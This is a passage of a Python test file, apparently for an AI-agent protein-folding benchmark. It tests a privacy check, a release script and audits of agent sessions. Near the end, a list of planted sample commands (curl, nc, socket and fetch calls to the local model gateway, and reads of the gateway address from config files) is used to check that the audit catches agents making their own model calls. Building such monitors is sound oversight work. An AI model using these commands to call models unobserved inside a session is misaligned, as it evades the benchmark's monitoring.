#!/usr/bin/env python3
# Copyright 2026 Google LLC
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     https://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.
"""The scripts beside the benchmark's code, and the files that start it.

    python tests/test_scripts.py [WORD ...]        or        python -m pytest tests/test_scripts.py

  check_private.py    what it reads of a path (its lines, its name, where a link points), a home directory in the places where
                      it could be the end of a relative path, what it passes over, and a copy of the repository that is no
                      checkout, where it goes by .gitignore as git would (a `*` stands for one name)
  check_release.sh    its steps can be chosen, one word each; step 3 holds the pipeline to the baseline's score, so a scorer
                      that fails is seen; what a machine lacks is no failure, and the last lines name what was not checked:
                      a job file whose dry run this machine cannot plan (step 2) as well as the pipeline (step 3)
  the audits          the paths of every interface the gateway serves, the endpoint variables and the settings keys of every
                      agent description are known to the audit of model calls; planted calls are reported; a directory
                      without records is an error; the audit of what the sandbox's filter refuses reports each kind by
                      counts and words, reads the value of an option of nc one way (in quotes, in $( ), in backticks),
                      takes a copy of nc under another suffix for nc and a file that is compiled or read for none, what
                      a command printed for no word of the command, and words a tab apart for no encoded data; reads
                      socat's addresses in quotes, in small letters and under their short names; reads a command of
                      Codex without its wrapper as well; counts a record it cannot read apart and ends with an error;
                      and takes a time that grows with the size of a record and no faster; what a test here starts is
                      ended whole where its time runs out
  the dataset builds  find_pdb.py takes its directory as the other scripts do; a failed download of server models is not
                      taken for a fetched target; the build of the CASP12 references writes no set, and ends before it
                      writes anything where an entry of the PDB is missing or the downloads give another set; a
                      download of the CASP12 files, or of the CASP16 files, that was cut is fetched again by the next
                      run; a model on which the scoring program failed is no score in check_scorer.py's comparison
  the launcher        an old Python, and a package installed without its checkout, get one sentence; the installed command
                      finds its package under the Python of the sessions; Python 3.11 can read every file of the repository
  the workflow        runs the tests of every place pyproject.toml names, under the oldest Python too, and says what a run
                      without sessions leaves unchecked
The data scripts have their tests beside them (scripts/data/test_data_scripts.py). No test here uses the network.
"""
import ast
import importlib.util
import io
import json
import os
import re
import shlex
import shutil
import signal
import subprocess
import sys
import tarfile
import time
import tokenize

import support as T

REPO = T.REPO
HOME = "/" + "home" + "/" + "jsmith"                 # put together here, so that this file holds nothing the check of the repository reports
MAIL = "john.smith" + "@" + "corp-mail.com"
PROJECT = "projects" + "/my-team-prod-1234"
HOST = "node-17.c.my-team-prod-1234" + ".internal"


def run(*cmd, env=None, cwd=None, timeout=300):
    """-> (exit code, what it printed, what it wrote to the error stream). In a process group of its own, all of which is
    ended where the time runs out or the tests are stopped: ended alone, a script left behind the processes it had
    started (of an audit that did not end its eight, one of them at work for good)."""
    p = subprocess.Popen([str(c) for c in cmd], stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, env=env, cwd=cwd or T.base(), start_new_session=True)
    try:
        out, err = p.communicate(timeout=timeout)
    except BaseException:
        os.killpg(p.pid, signal.SIGKILL)
        p.communicate()
        raise
    return p.returncode, out, err


def write(path, text=""):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w") as f:
        f.write(text)
    return path


def module(path, name):
    spec = importlib.util.spec_from_file_location(name, path)
    m = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(m)
    return m


def text(*parts):
    with open(os.path.join(REPO, *parts)) as f:
        return f.read()


# ------------------------------------------------------------------------------------------------ the check before a push
def a_repository_with_private_things(d):
    """A made-up copy of a repository with the check in it, and in it what a person or a machine leaves behind: in places
    git would publish and in places .gitignore names. -> (its directory, what the check must report, sorted)."""
    repo = os.path.join(d, "repo")
    for f in ("scripts/check_private.py", "dfbench/__init__.py", "dfbench/config.py", "dfbench/publish.py"):
        os.makedirs(os.path.dirname(os.path.join(repo, f)), exist_ok=True)
        shutil.copy(os.path.join(REPO, f), os.path.join(repo, f))
    # (the forms the repository's own .gitignore has or had: a name at any depth, a name or a path from the top, for directories alone or for anything)
    write(repo + "/.gitignore", "# what a machine adds\nmachine.json\n/runs/\n/data\n/datasets/*/exclude_proposed.txt\n__pycache__/\n*.pyc\ndfbench/scoring/bin/\n"
          "datasets/*/references/\ndocker/context/\n")
    # what git would publish: lines of files, names of files, the place a link points to
    write(repo + "/notes.txt", f"kept at {HOME}/notes\n")
    write(repo + "/docs/runs/x.txt", f"{HOME}/runs is not the runs directory at the top\n")
    write(repo + "/results/run_on_zebrahost_node/units.jsonl", "{}\n")
    write(repo + f"/docs/from {MAIL}/x.txt", "nothing in it\n")
    os.makedirs(repo + "/datasets/casp16")
    os.symlink(HOME + "/refs", repo + "/datasets/casp16/references")      # leads nowhere here; `references/` in .gitignore names a directory, not a link
    write(repo + "/bare.txt", "the session wrote to /" + "home/work/x\n")
    write(repo + "/cloud.txt", f"in {PROJECT}/locations/eu\nfrom {HOST}, by {MAIL}\n")
    # ... a home directory right after a letter, and after an escaped line break (where it could as well be the end of a relative path)
    write(repo + "/flags.txt", f"gcc -I{HOME}/include x.c\nits last words: done\\n{HOME}/notes\n")
    # ... and what lies further down than a path of .gitignore reaches: a `*` there stands for one name, and `/data` is the one at the top
    write(repo + "/datasets/casp16/build/references/note.txt", f"copied from {HOME}/refs\n")
    write(repo + "/datasets/casp12/build/exclude_proposed.txt", f"{HOME}/raw\n")
    write(repo + "/scripts/data/where.txt", f"the downloads lie in {HOME}/data\n")
    # what it would not: ignored places, what lies where a link leads, a session's own directory as `dfb publish` and a run name it, made-up examples
    write(repo + "/machine.json", json.dumps({"RUNTIME": HOME + "/rt"}))
    write(repo + "/runs/r1/run.json", json.dumps({"runs_dir": HOME + "/runs"}))
    write(repo + "/data/casp/raw12/page.html", f"fetched into {HOME}/data\n")
    write(repo + "/datasets/casp12/exclude_proposed.txt", f"{HOME}/raw\n")
    write(repo + "/docker/context/fetched.txt", f"from {HOME}/downloads\n")
    write(repo + "/dfbench/scoring/bin/TMscore", f"built in {HOME}/build\n")
    write(repo + "/datasets/casp12/references/T0859-D1.pdb", f"REMARK made in {HOME}\n")
    write(repo + "/dfbench/__pycache__/x.pyc", f"{HOME}\n")
    write(d + "/outside.txt", f"{HOME}/elsewhere\n")
    os.symlink("../outside.txt", repo + "/a_link")
    write(repo + "/published.txt", "My own files are in <private>/" + "home/work, on the examiner's side in sessions/t000.private/" + "home/work.\nsee /" + "home/alice/work, "
          "write to someone@example.com\nin projects/the-sessions-project and projects/acme-42, on node-17.c.acme-42.internal\n")
    return repo, sorted(["bare.txt:1: /" + "home/work", f"cloud.txt:1: {PROJECT}", f"cloud.txt:2: {HOST}", f"cloud.txt:2: {MAIL}",
                         f"datasets/casp12/build/exclude_proposed.txt:1: {HOME}", f"datasets/casp16/build/references/note.txt:1: {HOME}",
                         f"datasets/casp16/references: the link leads to {HOME}", f"docs/from {MAIL}/x.txt: its name holds {MAIL}",
                         f"docs/runs/x.txt:1: {HOME}", f"flags.txt:1: {HOME}", f"flags.txt:2: {HOME}", f"notes.txt:1: {HOME}",
                         "results/run_on_zebrahost_node/units.jsonl: its name holds zebrahost", f"scripts/data/where.txt:1: {HOME}"])


def test_the_privacy_check_reads_lines_names_and_where_links_point():
    d = T.scratch("private")
    repo, want = a_repository_with_private_things(d)
    check = (sys.executable, repo + "/scripts/check_private.py", "--word", "zebrahost")
    # a copy that is no checkout (an unpacked archive): everything but what .gitignore names
    code, out, err = run(*check)
    assert code == 1 and sorted(out.splitlines()[:-1]) == want and out.splitlines()[-1] == f"{len(want)} places look private", out + err
    # a checkout: the same answer, so the reader of .gitignore above agrees with git on every form that file has
    if shutil.which("git"):
        assert run("git", "init", "-q", repo)[0] == 0
        code, out, err = run(*check)
        assert code == 1 and sorted(out.splitlines()[:-1]) == want, out + err
        shutil.rmtree(repo + "/.git")
    # with those gone, nothing is left: the ignored places, the link to a file elsewhere and the made-up examples are passed over
    for f in ("notes.txt", "docs", "results", "datasets/casp16/references", "bare.txt", "cloud.txt", "flags.txt", "datasets/casp16/build", "datasets/casp12/build", "scripts/data"):
        (shutil.rmtree if os.path.isdir(os.path.join(repo, f)) and not os.path.islink(os.path.join(repo, f)) else os.remove)(os.path.join(repo, f))
    code, out, err = run(*check)
    assert code == 0 and "nothing of what is looked for was found" in out, out + err


# ------------------------------------------------------------------------------------------------ the check before a change is sent
def test_the_release_check_holds_the_pipeline_to_the_baselines_score():
    T.needs_run()
    from dfbench import config as C
    from dfbench import datasets
    if datasets.missing_references("casp16"):
        T.skip("the reference structures of casp16 are not here (datasets/casp16/README.md)")
    env = dict(os.environ, DFB_PYTHON=sys.executable, DFB_CHECKS="3")
    if C.MACHINE_FILE:
        env["DFB_MACHINE"] = C.MACHINE_FILE
    code, out, err = run(os.path.join(REPO, "scripts", "check_release.sh"), env=env, timeout=900)
    assert code == 0 and "passed (of the four steps, only: 3)" in out and "all checks passed" not in out, out[-3000:] + err[-3000:]
    assert out.count("GDT_TS 7.3, TM-score 0.074, lDDT 4.4; 20 of 20 targets with a model") == 2, out[-3000:]
    assert re.search(r"\n1\s+none\s+baseline-extended\s+\S+\s+7\.3 ± 0\.0 \(2\)", out), "the board of the subset has the row of the two runs:\n" + out[-3000:]
    assert "== 1." not in out and "== 4." not in out
    # the same step in a copy of the repository whose scorer fails for every model: every row gets 0.0 and an error, the run
    # ends well, and only the score tells. (Exit codes alone let this through as `all checks passed`.)
    copy = os.path.join(T.scratch("release"), "repo")
    os.makedirs(copy)
    shutil.copy(os.path.join(REPO, "dfb"), copy)
    shutil.copytree(os.path.join(REPO, "scripts"), copy + "/scripts", ignore=shutil.ignore_patterns("__pycache__"))
    shutil.copytree(os.path.join(REPO, "dfbench"), copy + "/dfbench", ignore=shutil.ignore_patterns("__pycache__", "TMscore"))
    for n in ("agents", "datasets", "prompts", "configs", "vendor"):
        os.symlink(os.path.join(REPO, n), os.path.join(copy, n))
    write(copy + "/dfbench/scoring/bin/TMscore", "#!/bin/sh\necho 'a scorer that fails' >&2\nexit 1\n")
    os.chmod(copy + "/dfbench/scoring/bin/TMscore", 0o755)
    code, out, err = run(copy + "/scripts/check_release.sh", env=env, timeout=900)
    assert code != 0 and "NOT the baseline's score on these targets" in err and "passed" not in out, out[-3000:] + err[-3000:]
    assert out.count("GDT_TS 0.0, TM-score 0.0") == 2, out[-3000:]
    # a step that is none of the four
    code, out, err = run(os.path.join(REPO, "scripts", "check_release.sh"), env=dict(env, DFB_CHECKS="3 5"))
    assert code == 2 and "the steps are 1 2 3 4" in err and not out.strip(), out + err


# Stands where the release check finds its Python: it has what the tests need (-c) and does not run them (-m); what else it
# is given (the question what this machine lets the tests do) the real one answers.
STAND_IN = '''#!/bin/sh
case "$1" in -c) exit 0;; -m) echo "(the tests themselves are not run by this stand-in)"; exit 0;; esac
exec %s "$@"
'''
# Stands where the release check finds ./dfb: a run that ends before its first session, as the check before a run ends it.
REFUSED = '''#!/bin/sh
cat >&2 <<'SAID'
%s
SAID
exit 1
'''
LACKS = "this machine lacks what these runs need:\n%s\n`dfb doctor` says more; the closed-book setting needs no data; (--no-preflight starts all the same.)"


def test_the_release_check_goes_on_where_a_machine_lacks_something_and_names_it():
    """The check failed where a machine lacked what one step needs (no sandbox: the pipeline), and said nothing of what its
    tests had skipped (no Docker: every test of container isolation; no earlier runs: every comparison with them):
    `passed` meant something else on every machine, and nothing said what."""
    d = T.scratch("release_lacks")
    script = os.path.join(REPO, "scripts", "check_release.sh")
    # steps that are none of the four, or written without a space between them: nothing is run, and nothing is called passed
    for given in ("234", "12", " ", "3 5", "2,3", "0"):
        code, out, err = run(script, env=dict(os.environ, DFB_CHECKS=given))
        assert code == 2 and "the steps are 1 2 3 4" in err and not out.strip(), (given, out, err)
    # Step 1 on a machine without Docker, without the earlier runs and code: the tests skip what needs them, and the last
    # lines of the check name it.
    python = write(d + "/python", STAND_IN % shlex.quote(sys.executable))
    os.chmod(python, 0o755)
    env = {k: v for k, v in os.environ.items() if not k.startswith("DFB_EARLIER_")}
    env.update(DFB_PYTHON=python, DFB_CHECKS="1", DFB_DOCKER=d + "/no-docker-here")
    code, out, err = run(script, env=env)
    last = out.split("== passed (of the four steps, only: 1)\n", 1)
    assert code == 0 and len(last) == 2 and last[1].startswith("Not checked on this machine"), out + err
    for need in ("containers", "earlier runs", "earlier code"):
        assert f"   NOT HERE  {need}: " in last[0] and f"\n  step 1, the tests, {need}: " in last[1], (need, out)
    assert "DFB_DOCKER" in last[1] and "DFB_EARLIER_RUNS" in last[1] and "DFB_EARLIER_REPOSITORY" in last[1], "the lines say what to name"
    assert "NOT HERE  models" not in out and "   models: DFB_E2E is not 1" in last[0], "that no test calls a model is no lack"
    # Step 3 where the run is refused for what the machine lacks: not run, named at the end, and no failure. A description
    # or a program of the repository that does not work is a failure, and so is every other end of the run. (Stand-ins
    # for ./dfb beside copies of the script.)
    def with_dfb(name, said):
        copy = os.path.join(d, name)
        shutil.copytree(os.path.join(REPO, "scripts"), copy + "/scripts", ignore=shutil.ignore_patterns("__pycache__"))
        os.chmod(write(copy + "/dfb", REFUSED % said), 0o755)
        return run(copy + "/scripts/check_release.sh", env=dict(os.environ, DFB_PYTHON=sys.executable, DFB_CHECKS="3"))

    code, out, err = with_dfb("machine", LACKS % "  sandbox (Landlock in the kernel): Landlock version 4; a session's sandbox needs version 6 or newer\n"
                              "  agent baseline-extended starts inside a session: the sandbox does not start here\n  reference structures of casp16: 75 of 75 are missing")
    lacking = "sandbox (Landlock in the kernel): Landlock version 4; a session's sandbox needs version 6 or newer; reference structures of casp16: 75 of 75 are missing"
    assert code == 0 and f"   not run: this machine lacks what the step needs: {lacking}\n" in out, out + err
    assert out.rstrip().endswith(f"\n== no step was run (asked for: 3)\nNot checked on this machine, which lacks what it needs (no failure; a release is checked where nothing is "
                                 f"listed here):\n  step 3, the pipeline with the agent that needs no model: this machine lacks {lacking}"), out
    for name, said in (("agent", LACKS % "  agent baseline-extended: its program is not there\n  agent baseline-extended starts inside a session: no program"),
                       ("other", "Traceback (most recent call last):\n  File \"run.py\", line 1\nKeyError: 'something else'")):
        code, out, err = with_dfb(name, said)
        assert code == 1 and "passed" not in out and "no step was run" not in out and "Not checked" not in out and said.split("\n")[-1] in err, (name, out, err)
    # ... and a run of this code, in its own words. A machine without the Python of the sessions: the check before a run
    # names it (where the reference structures are not on the machine either, the run says that first)
    from dfbench import config as C
    env = dict(os.environ, DFB_PYTHON=sys.executable, DFB_CHECKS="3", RUNTIME=d + "/no-python-of-the-sessions")
    if C.MACHINE_FILE:
        env["DFB_MACHINE"] = C.MACHINE_FILE
    code, out, err = run(script, env=env, timeout=900)
    assert code == 0 and "   not run: this machine lacks what the step needs: " in out, out[-3000:] + err[-3000:]
    assert "Python of the sessions: " + d + "/no-python-of-the-sessions" in out or "reference structures of the dataset casp16 are missing" in out, out[-3000:]
    assert "== no step was run (asked for: 3)" in out and "passed" not in out and "\n  step 3, the pipeline with the agent that needs no model: this machine lacks " in out, out[-3000:]
    # A checkout without the reference structures (they are not in the repository): the run says so before it looks at
    # anything else. Here: a copy of the repository whose dataset has everything but them.
    copy = os.path.join(d, "no_references")
    os.makedirs(copy + "/datasets")
    shutil.copy(os.path.join(REPO, "dfb"), copy)
    shutil.copytree(os.path.join(REPO, "scripts"), copy + "/scripts", ignore=shutil.ignore_patterns("__pycache__"))
    shutil.copytree(os.path.join(REPO, "dfbench"), copy + "/dfbench", ignore=shutil.ignore_patterns("__pycache__"), symlinks=True)
    shutil.copytree(os.path.join(REPO, "datasets", "casp16"), copy + "/datasets/casp16", ignore=shutil.ignore_patterns("__pycache__", "references"))
    for n in ("agents", "prompts", "configs", "vendor"):
        os.symlink(os.path.join(REPO, n), os.path.join(copy, n))
    env = dict(os.environ, DFB_PYTHON=sys.executable, DFB_CHECKS="3")
    if C.MACHINE_FILE:
        env["DFB_MACHINE"] = C.MACHINE_FILE
    code, out, err = run(copy + "/scripts/check_release.sh", env=env, timeout=900)
    assert code == 0 and re.search(r"   not run: this machine lacks what the step needs: \d+ reference structures of the dataset casp16 are missing", out), out[-3000:] + err[-3000:]
    assert "== no step was run (asked for: 3)" in out and "passed" not in out, out[-3000:]


# Stands where the release check finds ./dfb, for its second step: no agent is listed, and the dry run of a job file ends
# as a dry run ends where the machine lacks the references of the file's dataset (paper_casp12.toml) or the libraries of
# its evaluators (quick.toml); what the dry run of every other job file does is filled in.
DRY = '''#!/bin/sh
[ "$1" = agents ] && exit 0
case "$3" in
*/paper_casp12.toml) echo "56 reference structures of the dataset casp12 are missing (datasets/casp12/README.md says how to get them), e.g. ['T0863-D1', 'T0863-D2', 'T0864-D1']" >&2; exit 1;;
*/quick.toml) echo "the physics evaluator needs /opt/dfb/evaluators/openmm, which is not here; the rosetta evaluator needs /opt/x/pyrosetta, /opt/x/rosetta, which is not here. \\`dfb doctor\\` says what this machine has; the benchmark's image has everything but the data (\\`dfb --docker ...\\`); \\`--evaluator none\\` needs nothing." >&2; exit 1;;
esac
%s
'''


def test_the_release_check_goes_on_past_a_job_file_this_machine_cannot_plan():
    """The second step ended the whole check where the dry run of a job file ended: on a machine with the reference structures
    of one dataset alone (the quick start builds those of CASP16; a job file of CASP12 then cannot be planned), and on
    every machine without the evaluators' libraries, a new checkout among them. Steps 3 and 4 never ran, and the last
    lines, which name what a machine could not check, were not printed: the one case the page of the check says is no
    failure. A dry run that ends for another reason is a failure as before, and so is one that names no run."""
    d = T.scratch("release_job_files")

    def with_dfb(name, others):
        copy = os.path.join(d, name)
        shutil.copytree(os.path.join(REPO, "scripts"), copy + "/scripts", ignore=shutil.ignore_patterns("__pycache__"))
        os.symlink(os.path.join(REPO, "configs"), copy + "/configs")
        os.chmod(write(copy + "/dfb", DRY % others), 0o755)
        return run(copy + "/scripts/check_release.sh", env=dict(os.environ, DFB_PYTHON=sys.executable, DFB_CHECKS="2"))

    files = sorted(f for f in os.listdir(os.path.join(REPO, "configs")) if f.endswith(".toml") and "[[runs]]" in text("configs", f))
    assert {"paper_casp12.toml", "quick.toml"} < set(files) and len(files) >= 4, files
    code, out, err = with_dfb("lacks", 'echo "name: what the run is"; echo "dfb run -a one -m x"; echo "dfb run -a two -m y"')
    references = "56 reference structures of the dataset casp12 are missing (datasets/casp12/README.md says how to get them), e.g. ['T0863-D1', 'T0863-D2', 'T0864-D1']"
    libraries = "the physics evaluator needs /opt/dfb/evaluators/openmm, which is not here; the rosetta evaluator needs /opt/x/pyrosetta, /opt/x/rosetta, which is not here"
    assert code == 0 and not err.strip(), out + err
    lines = out.split("\n")
    assert lines[lines.index("== 2. the job files and the agent descriptions") + 1:][:len(files)] == [
        f"configs/{f}: " + (f"not expanded: this machine lacks what its runs are planned with: {references}" if f == "paper_casp12.toml" else
                            f"not expanded: this machine lacks what its runs are planned with: {libraries}" if f == "quick.toml" else "2 runs") for f in files], out
    assert out.rstrip().endswith("\n== passed (of the four steps, only: 2)\nNot checked on this machine, which lacks what it needs (no failure; a release is checked where nothing is "
                                 f"listed here):\n  step 2, the job file configs/paper_casp12.toml was not expanded: {references}\n"
                                 f"  step 2, the job file configs/quick.toml was not expanded: {libraries}"), out
    # every other end of a dry run is a failure of the file or of the code, with the dry run's own words; and so is a dry run that names no run
    for name, others, said in (("fails", "echo \"Traceback (most recent call last):\" >&2; echo \"KeyError: 'something else'\" >&2; exit 1", "KeyError: 'something else'"),
                               ("refused", "echo 'no agent \"one\": there are claude-code, codex (agents/README.md)' >&2; exit 1", 'no agent "one"'),
                               ("nothing", "exit 0", ": its dry run names no run")):
        code, out, err = with_dfb(name, others)
        assert code == 1 and said in err and "passed" not in out and "Not checked" not in out, (name, out, err)
    # ... and a run of this code, in its own words: a copy of the repository whose dataset CASP12 has everything but its
    # reference structures. Its job file is not expanded, the others are (on a machine with the evaluators' libraries),
    # the agent descriptions are looked at, and the last lines name the file.
    from dfbench import config as C
    copy = os.path.join(d, "no_references")
    os.makedirs(copy + "/datasets")
    shutil.copy(os.path.join(REPO, "dfb"), copy)
    shutil.copytree(os.path.join(REPO, "scripts"), copy + "/scripts", ignore=shutil.ignore_patterns("__pycache__"))
    shutil.copytree(os.path.join(REPO, "dfbench"), copy + "/dfbench", ignore=shutil.ignore_patterns("__pycache__"), symlinks=True)
    shutil.copytree(os.path.join(REPO, "datasets", "casp12"), copy + "/datasets/casp12", ignore=shutil.ignore_patterns("__pycache__", "references"))
    for n in ("agents", "prompts", "configs", "vendor", "datasets/casp16"):
        os.symlink(os.path.join(REPO, n), os.path.join(copy, n))
    env = dict(os.environ, DFB_PYTHON=sys.executable, DFB_CHECKS="2")
    if C.MACHINE_FILE:
        env["DFB_MACHINE"] = C.MACHINE_FILE
    code, out, err = run(copy + "/scripts/check_release.sh", env=env, timeout=900)
    assert code == 0 and "== passed (of the four steps, only: 2)\nNot checked on this machine" in out, out[-3000:] + err[-3000:]
    assert re.search(r"\n  step 2, the job file configs/paper_casp12\.toml was not expanded: (56 reference structures of the dataset casp12 are missing|the \w+ evaluator needs )", out), out[-3000:]
    assert re.search(r"\nclaude-code: .+\n", out), "the agent descriptions are looked at after the job files:\n" + out[-3000:]


def test_the_workflow_and_the_release_check_run_every_place_where_tests_lie():
    import tomllib
    with open(os.path.join(REPO, "pyproject.toml"), "rb") as f:
        project = tomllib.load(f)
    places = project["tool"]["pytest"]["ini_options"]["testpaths"]
    assert sorted(places) == ["docker", "scripts/data", "tests"] and all(os.path.isdir(os.path.join(REPO, p)) for p in places)
    # both give pytest no path, so that pyproject.toml's list holds: named `tests`, the data scripts and the image's files were never tested
    for f in (".github/workflows/tests.yml", "scripts/check_release.sh"):
        lines = [x for x in text(f).split("\n") if "-m pytest" in x and not x.lstrip().startswith("#")]
        assert len(lines) == 1, (f, lines)
        after = lines[0].split("-m pytest", 1)[1].split()
        assert not [w for w in after if not w.startswith("-") and w != "no:cacheprovider"], f"{f} names a place to pytest: {lines[0].strip()}"
    # the release check says which Python it needs before it starts the tests with it (stand-ins: one that has everything, one that has nothing)
    yes, no = shutil.which("true"), shutil.which("false")
    if yes and no:
        code, out, err = run(os.path.join(REPO, "scripts", "check_release.sh"), env=dict(os.environ, DFB_PYTHON=yes, DFB_CHECKS="1"))
        assert code == 0 and "== 1. the tests" in out and "passed (of the four steps, only: 1)" in out, out + err
        code, out, err = run(os.path.join(REPO, "scripts", "check_release.sh"), env=dict(os.environ, DFB_PYTHON=no, DFB_CHECKS="1"))
        assert code == 1 and "need pytest, numpy and scipy" in err and "DFB_PYTHON=" in err and "passed" not in out, out + err


def test_the_workflow_says_what_a_run_without_sessions_leaves_unchecked_and_what_it_holds():
    """The workflow said which tests a hosted runner skips, and not what follows: no test there runs a session, so a fault
    in the books of a run passed a green run, and so did a wrong primary score, since the scorer's own tests could not
    tell GDT_TS from GDT_HA. The scorer's measures and the measures in a run's lines are now tested without a session;
    for the rest the workflow says that a green run does not cover it."""
    said = " ".join(x.lstrip("# ") for x in text(".github", "workflows", "tests.yml").split("\n") if x.startswith("#"))
    assert "What a green run here does not say: nothing here runs a session" in said and "is not checked here: a fault there passes" in said, said
    needs_a_session = lambda f: len(re.findall(r"\bneeds_(?:sandbox|run)\(|\bsandbox_missing\(", text("tests", f)))      # noqa: E731
    # what it names as skipped does need a session, in most of its tests; what it names as held needs none
    for f in ("test_run.py", "test_run_safety.py"):
        assert f"tests/{f}" in said and needs_a_session(f) > len(re.findall(r"^def test_", text("tests", f), re.M)) / 2, (f, needs_a_session(f))
    assert "(tests/test_scoring.py)" in said and needs_a_session("test_scoring.py") == 0 == needs_a_session("test_scoring_hard.py")
    held = text("tests", "test_scoring.py")
    for name in ("test_gdt_ts_and_gdt_ha_are_two_measures_and_both_percentages", "test_the_lddt_is_the_one_the_rules_define", "test_the_lines_of_a_run_hold_the_scorers_measures_each_under_its_name"):
        assert f"def {name}():" in held, name
    # ... and the workflow installs no Python of the sessions, as it says: only the scorer and the examiner's libraries
    steps = [x.strip() for x in text(".github", "workflows", "tests.yml").split("\n") if not x.lstrip().startswith("#")]
    assert "dfbench/scoring/build.sh" in steps and "python -m pip install numpy scipy pytest" in steps and not [x for x in steps if "session-python" in x or "RUNTIME" in x], steps
    # how long the tests take is said alike where it is said (it was ten minutes in one place and half an hour in the other)
    how_long = [re.search(r"python -m pytest +#? *everything that needs no model and no earlier results\W+(about [a-z ]+)", text("tests", f)) for f in ("conftest.py", "README.md")]
    assert all(how_long) and how_long[0].group(1) == how_long[1].group(1), [m and m.group(1) for m in how_long]


# ------------------------------------------------------------------------------------------------ the audits of finished runs
AUDIT = os.path.join(REPO, "scripts", "audit", "own_model_calls.py")
# a path of every kind of call each interface of the gateway serves: a new interface gets its paths here, and with them in the audit
CALLS = {"anthropic": ("/v1/messages", "/v1/messages/count_tokens"),
         "openai-responses": ("/v1/responses",),
         "openai-chat": ("/v1/chat/completions",),
         "gemini": ("/v1beta/models/gemini-4-neon:streamGenerateContent", "/v1beta/models/gemini-4-neon:generateContent", "/v1/models/gemini-4-neon:countTokens")}


def test_the_audit_knows_every_call_the_gateway_serves_and_every_endpoint_an_agent_is_given():
    from dfbench.sandbox import gateway_api as G
    audit = module(AUDIT, "own_model_calls")
    assert set(CALLS) == set(G.CALL), f"the gateway serves interfaces this test has no paths of: {sorted(set(G.CALL) - set(CALLS))}"
    for api, paths in CALLS.items():
        for p in paths:
            assert G.CALL[api].match(p), (api, p)
            assert audit.API.search(p), f"the audit does not know the path of a model call of the {api} interface: {p}"
    # ... and the gateway of the ChatGPT login, which serves the model call with no version before it
    assert '("POST", "/responses")' in text("dfbench", "sandbox", "gateway_chatgpt.py") and audit.API.search("http://127.0.0.1:41234/abc/responses"), "the audit does not know that path"
    # where a session's endpoint is told to its agent program: an environment variable, or a line of a settings file
    seen, keys = 0, set()
    for name in sorted(os.listdir(os.path.join(REPO, "agents"))):
        f = os.path.join(REPO, "agents", name, "agent.json")
        if not os.path.isfile(f):
            continue
        with open(f) as g:
            description = json.load(g)

        def walk(x, key=""):
            if isinstance(x, dict):
                for k, v in x.items():
                    yield from walk(v, k)
            elif isinstance(x, list):
                for v in x:
                    yield from walk(v, key)
            elif isinstance(x, str) and "{PORT}" in x:
                yield key, x

        for key, value in walk(description):
            seen += 1
            assert audit.ADDR.search(value), f"agents/{name}: the audit does not know the address {value[:60]!r}"
            if re.fullmatch(r"[A-Z][A-Z0-9_]*", key):
                assert audit.ADDR.search("$" + key), f"agents/{name}: the audit does not know the endpoint variable {key}"
            else:
                # A settings file: the name under which the address stands in it (a line `name = "..."` or `"name": "..."`;
                # a field of a description that holds the address alone is that name itself). A session reads the address
                # from its file by that name; the address itself (127.0.0.1) is in no command it then runs.
                names = re.findall(r'([A-Za-z_][A-Za-z0-9_]*)\\?"?\s*[=:]\s*\\?"[^"\n]*\{PORT\}', value) or [key]
                keys.update(names)
                for n in names:
                    assert audit.ADDR.search(n), f"agents/{name}: the audit does not know the settings key {n}, under which a session finds its endpoint"
    assert seen >= 8 and {"base_url", "model_catalog_url", "baseURL"} <= keys, (seen, keys)


PLANTED = [  # (reported?, what a session ran)
    (True, 'curl -s "$ANTHROPIC_BASE_URL/v1/messages" -d @body.json'),
    (True, "curl -s http://127.0.0.1:41234/abc/v1/chat/completions -d @body.json"),
    (True, 'curl -s "$GOOGLE_GEMINI_BASE_URL/v1beta/models/gemini-4-neon:streamGenerateContent" -d @b.json'),
    (True, "python3 -c \"import socket; s = socket.create_connection(('127.0.0.1', 41234)); s.sendall(b'POST /abc/v1/chat/completions HTTP/1.1')\""),
    (True, "node -e \"fetch(process.env.MINI_BASE_URL + '/chat/completions', {method: 'POST', body: '{}'}).then(r => r.text())\""),
    (True, "printf 'POST /abc/v1/chat/completions HTTP/1.1' | nc 127.0.0.1 41234"),
    (True, "python3 -c \"import requests; print(requests.request('POST', 'http://127.0.0.1:41234/abc/v1/chat/completions', json={}).text)\""),
    (True, "node -e \"fetch(process.env.GOOGLE_GEMINI_BASE_URL + '/v1beta/models/m:streamGenerateContent', {method: 'POST'})\""),
    (True, "node -e \"require('net').connect(41234, 'localhost')\""),
    (True, "python3 -c \"import asyncio; asyncio.run(asyncio.open_connection('127.0.0.1', 41234))\""),
    (True, "curl -s https://aiplatform.googleapis.com/v1/projects/p/locations/global/publishers/anthropic/models/m:rawPredict -d '{\"tools\": [{\"type\": \"web_search_20250305\"}]}'"),
    # a Codex session is told its gateway in a settings file: the address is read from there, and stands in no command
    (True, "URL=$(grep -m1 '^base_url' \"$CODEX_HOME/config.toml\" | cut -d'\"' -f2); curl -s \"$URL/responses\" -d @body.json"),
    (True, "python3 -c \"import os, tomllib, urllib.request; c = tomllib.load(open(os.environ['CODEX_HOME'] + '/config.toml', 'rb')); "
           "u = c['model_providers']['gateway']['base_url']; print(urllib.request.urlopen(urllib.request.Request(u + '/responses', data=b'{}')).read())\""),
    (True, "curl -s \"$(grep -m1 model_catalog_url \"$CODEX_HOME/config.toml\" | cut -d'\"' -f2)\""),
    (False, "python3 fold.py --steps 2000 > log.txt"),
    (False, "hhblits -i query.fasta -d seqdb/UniRef30_2023_02/UniRef30_2023_02 -n 3 -cpu 2"),
    (False, "python3 -c \"nc = 12; print(nc, requests_left)\""),
    (False, "python3 analyse.py --answers out/responses.json"),
    (False, "grep -c base_url notes.md"),
]


def test_the_audit_reports_planted_calls_and_refuses_a_directory_without_records():
    d = T.scratch("audit")
    runs = []
    for k, (reported, command) in enumerate(PLANTED):
        record = {"type": "assistant", "message": {"content": [{"type": "tool_use", "name": "Bash", "input": {"command": command}}]}}
        runs.append(os.path.join(d, "runs", f"r{k:02d}"))
